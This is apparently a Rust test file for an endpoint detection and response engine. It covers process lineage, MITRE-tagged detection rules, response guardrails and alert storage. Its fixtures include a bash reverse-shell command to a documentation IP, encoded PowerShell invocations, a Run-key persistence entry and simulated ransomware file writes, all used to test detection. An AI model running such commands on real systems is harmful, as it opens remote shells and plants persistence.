use async_trait::async_trait;
use edr_core::detection::DetectionEngine;
use edr_core::event::{
    Event, EventKind, EvidenceBundle, FileOperation, Platform, ProcessKey, RegistryOperation,
    Responder, ResponseAction,
};
use edr_core::process_tree::ProcessTree;
use edr_core::response::{ResponseDispatcher, ResponseMode, ResponseStatus};
use edr_core::storage::Storage;
use std::path::Path;
use std::sync::Arc;

struct MockResponder;

#[async_trait]
impl Responder for MockResponder {
    async fn collect_evidence(
        &self,
        alert_id: &str,
        pid: u32,
        image_path: Option<&str>,
        lineage: &str,
    ) -> anyhow::Result<EvidenceBundle> {
        Ok(EvidenceBundle {
            alert_id: alert_id.to_string(),
            collected_at: chrono::Utc::now(),
            process_lineage: lineage.to_string(),
            binary_path: image_path.map(String::from),
            binary_sha256: None,
            notes: format!("mock evidence pid {pid}"),
        })
    }

    async fn kill(&self, pid: u32) -> anyhow::Result<String> {
        Ok(format!("mock killed {pid}"))
    }

    async fn quarantine(&self, file_path: &str) -> anyhow::Result<String> {
        Ok(format!("mock quarantined {file_path}"))
    }

    async fn isolate(&self) -> anyhow::Result<String> {
        Ok("mock isolated".to_string())
    }

    async fn undo_isolation(&self) -> anyhow::Result<String> {
        Ok("mock unisolated".to_string())
    }
}

#[test]
fn process_tree_prevents_pid_reuse_and_builds_lineage() {
    let mut tree = ProcessTree::default();
    let parent = ProcessKey::new(100, 1000);
    let child = ProcessKey::new(200, 2000);
    let reused = ProcessKey::new(200, 9999);

    tree.ingest(&Event::new(
        Platform::Windows,
        parent,
        "winword.exe",
        EventKind::ProcessStart {
            ppid: 1,
            parent_start_time_ms: 1,
            image: "C:\\Program Files\\winword.exe".into(),
            cmdline: "winword.exe report.docx".into(),
            user: "alice".into(),
            sha256: None,
        },
    ));

    tree.ingest(&Event::new(
        Platform::Windows,
        child,
        "powershell.exe",
        EventKind::ProcessStart {
            ppid: 100,
            parent_start_time_ms: 1000,
            image: "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe".into(),
            cmdline: "powershell.exe -enc UwB0AGEAcgB0AA==".into(),
            user: "alice".into(),
            sha256: None,
        },
    ));

    tree.ingest(&Event::new(
        Platform::Windows,
        reused,
        "notepad.exe",
        EventKind::ProcessStart {
            ppid: 1,
            parent_start_time_ms: 1,
            image: "C:\\Windows\\notepad.exe".into(),
            cmdline: "notepad.exe".into(),
            user: "alice".into(),
            sha256: None,
        },
    ));

    assert_eq!(tree.lineage_string(child, "powershell.exe"), "winword.exe(100) -> powershell.exe(200)");
    assert_eq!(tree.lineage_string(reused, "notepad.exe"), "notepad.exe(200)");
}

#[test]
fn loads_rules_and_detects_windows_and_linux_attacks() {
    let rules_dir = Path::new(env!("CARGO_MANIFEST_DIR")).join("../../rules");
    let mut engine = DetectionEngine::from_dir(&rules_dir).expect("load rules");
    assert!(engine.rules().len() >= 20, "expected >= 20 rules (12+ Linux, 8+ Windows)");

    let mut tree = ProcessTree::default();
    let word = ProcessKey::new(400, 1000);
    let ps = ProcessKey::new(401, 2000);

    let e1 = Event::new(
        Platform::Windows,
        word,
        "winword.exe",
        EventKind::ProcessStart {
            ppid: 10,
            parent_start_time_ms: 100,
            image: "C:\\winword.exe".into(),
            cmdline: "winword.exe".into(),
            user: "bob".into(),
            sha256: None,
        },
    );
    tree.ingest(&e1);

    let e2 = Event::new(
        Platform::Windows,
        ps,
        "powershell.exe",
        EventKind::ProcessStart {
            ppid: 400,
            parent_start_time_ms: 1000,
            image: "C:\\powershell.exe".into(),
            cmdline: "powershell.exe -EncodedCommand SQBFAFgA".into(),
            user: "bob".into(),
            sha256: None,
        },
    );
    tree.ingest(&e2);
    let alerts = engine.evaluate(&e2, &tree);
    assert!(alerts.iter().any(|a| a.mitre_id == "T1059.001"));
    assert!(alerts.iter().any(|a| a.mitre_id == "T1059.003"));

    // Registry Run key persistence
    let reg_ev = Event::new(
        Platform::Windows,
        ps,
        "powershell.exe",
        EventKind::RegistryOp {
            op: RegistryOperation::SetValue,
            key_path: "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run".into(),
            value_name: Some("Updater".into()),
            value_data: Some("C:\\Temp\\evil.exe".into()),
        },
    );
    let reg_alerts = engine.evaluate(&reg_ev, &tree);
    assert!(reg_alerts.iter().any(|a| a.mitre_id == "T1547.001"));

    // Linux reverse shell
    let lnx_ev = Event::new(
        Platform::Linux,
        ProcessKey::new(500, 3000),
        "bash",
        EventKind::ProcessStart {
            ppid: 1,
            parent_start_time_ms: 1,
            image: "/bin/bash".into(),
            cmdline: "bash -i >& /dev/tcp/198.51.100.10/4444 0>&1".into(),
            user: "www-data".into(),
            sha256: None,
        },
    );
    tree.ingest(&lnx_ev);
    let lnx_alerts = engine.evaluate(&lnx_ev, &tree);
    assert!(lnx_alerts.iter().any(|a| a.mitre_id == "T1059.004"));

    // Threshold ransomware rule (15 file writes)
    for i in 0..15 {
        let f_ev = Event::new(
            Platform::Windows,
            ProcessKey::new(777, 4000),
            "encryptor.exe",
            EventKind::FileOp {
                op: FileOperation::Write,
                path: format!("C:\\Users\\bob\\Documents\\file_{i}.locked"),
                new_path: None,
            },
        );
        let f_alerts = engine.evaluate(&f_ev, &tree);
        if i == 14 {
            assert!(f_alerts.iter().any(|a| a.mitre_id == "T1486"));
        }
    }
}

#[tokio::test]
async fn response_dispatcher_enforces_guardrails_and_circuit_breaker() {
    let responder = Arc::new(MockResponder);
    let mut disp = ResponseDispatcher::new(ResponseMode::Monitor, 2, responder);

    let mut alert = edr_core::detection::Alert {
        id: "a1".into(),
        timestamp: chrono::Utc::now(),
        rule_id: "WIN-001".into(),
        rule_name: "Encoded PowerShell".into(),
        mitre_id: "T1059.001".into(),
        mitre_tactic: "Execution".into(),
        severity: edr_core::detection::Severity::High,
        score: 85,
        platform: Platform::Windows,
        pid: 4242,
        process_name: "powershell.exe".into(),
        lineage: "powershell.exe(4242)".into(),
        summary: "test".into(),
        target_path: None,
        recommended_action: ResponseAction::Kill,
    };

    // Monitor mode -> PendingApproval
    let r1 = disp.handle_alert(&alert).await;
    assert_eq!(r1.status, ResponseStatus::PendingApproval);

    // Protected process -> BlockedProtected even in Enforce mode
    disp.set_mode(ResponseMode::Enforce);
    alert.process_name = "lsass.exe".into();
    let r_prot = disp.handle_alert(&alert).await;
    assert_eq!(r_prot.status, ResponseStatus::BlockedProtected);

    // Circuit breaker trips on 3rd action when max_actions_per_minute = 2
    alert.process_name = "evil.exe".into();
    assert_eq!(disp.handle_alert(&alert).await.status, ResponseStatus::Executed);
    assert_eq!(disp.handle_alert(&alert).await.status, ResponseStatus::Executed);
    assert_eq!(disp.handle_alert(&alert).await.status, ResponseStatus::BlockedCircuitBreaker);
    assert!(disp.is_circuit_tripped());
}

#[test]
fn sqlite_storage_persists_alerts() {
    let tmp = std::env::temp_dir().join(format!("edr_test_{}.db", uuid::Uuid::new_v4()));
    let storage = Storage::open(&tmp).expect("open sqlite");
    let alert = edr_core::detection::Alert {
        id: "alert-1".into(),
        timestamp: chrono::Utc::now(),
        rule_id: "WIN-001".into(),
        rule_name: "Test".into(),
        mitre_id: "T1059.001".into(),
        mitre_tactic: "Execution".into(),
        severity: edr_core::detection::Severity::High,
        score: 80,
        platform: Platform::Windows,
        pid: 1234,
        process_name: "powershell.exe".into(),
        lineage: "cmd.exe(100) -> powershell.exe(1234)".into(),
        summary: "test".into(),
        target_path: None,
        recommended_action: ResponseAction::Kill,
    };
    storage.insert_alert(&alert).unwrap();
    let loaded = storage.list_alerts(10).unwrap();
    assert_eq!(loaded.len(), 1);
    assert_eq!(loaded[0].mitre_id, "T1059.001");
    let _ = std::fs::remove_file(tmp);
}
